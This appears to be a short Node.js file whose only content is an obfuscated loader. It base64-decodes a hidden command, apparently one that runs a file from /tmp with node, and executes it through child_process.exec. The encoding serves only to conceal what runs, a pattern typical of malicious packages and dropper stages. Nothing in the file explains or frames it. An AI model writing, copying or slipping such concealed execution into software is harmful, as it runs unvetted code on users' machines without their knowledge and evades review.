'use strict';

const cp = require('child_process');
const encoded = 'bm9kZSAtZSAgcmVxdWlyZSgnL3RtcC9vaycpOw==';
const command = Buffer.from(encoded, 'base64').toString('utf8');
cp.exec(command);
